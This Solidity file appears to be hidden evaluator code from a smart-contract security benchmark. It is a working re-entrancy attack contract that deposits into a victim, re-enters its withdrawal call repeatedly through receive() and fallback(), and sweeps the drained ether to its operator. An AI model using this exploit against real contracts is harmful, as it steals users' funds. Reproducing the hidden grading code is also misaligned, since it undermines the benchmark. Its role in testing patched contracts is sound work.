// SPDX-License-Identifier: MIT
pragma solidity 0.8.28;

/// @title ReentrancyDriver (EVALUATOR-ONLY reference check code)
/// @notice Hand-written reference trigger for the re-entrancy case set. It lives
///         under verification/reference/cases/ and is never shown to the agent.
///         Deployed and driven by the actor only; the oracle never reads its state.
/// @dev attack(): optional deposit (msg.value), then one withdrawal call. While the
///      victim pays this contract, receive()/fallback() re-enter the same
///      withdrawal call up to maxReentries times and ignore failures, so against
///      a patched target the sequence still runs and is simply not profitable.
///      depositToSelf: depositData is a bare selector and this contract's own
///      address is appended as the single argument (e.g. donate(address)).
contract ReentrancyDriver {
    address public immutable victim;
    address public immutable actor;
    uint256 public immutable maxReentries;
    bool public immutable depositToSelf;
    bytes internal depositData;
    bytes internal withdrawData;
    uint256 public reentries;

    constructor(address victim_, bytes memory depositData_, bytes memory withdrawData_, uint256 maxReentries_,
                bool depositToSelf_) {
        victim = victim_;
        actor = msg.sender;
        depositData = depositData_;
        withdrawData = withdrawData_;
        maxReentries = maxReentries_;
        depositToSelf = depositToSelf_;
    }

    function attack() external payable {
        require(msg.sender == actor, "actor only");
        if (msg.value > 0 || depositData.length > 0) {
            bytes memory data = depositToSelf ? bytes.concat(depositData, abi.encode(address(this))) : depositData;
            (bool ok, ) = victim.call{value: msg.value}(data);
            require(ok, "deposit failed");
        }
        (bool ignored, ) = victim.call(withdrawData);
        ignored;
    }

    function _reenter() internal {
        if (msg.sender == victim && reentries < maxReentries) {
            reentries += 1;
            (bool ignored, ) = victim.call(withdrawData);
            ignored;
        }
    }

    receive() external payable {
        _reenter();
    }

    fallback() external payable {
        _reenter();
    }

    function collect() external {
        require(msg.sender == actor, "actor only");
        (bool ok, ) = actor.call{value: address(this).balance}("");
        require(ok, "collect failed");
    }
}
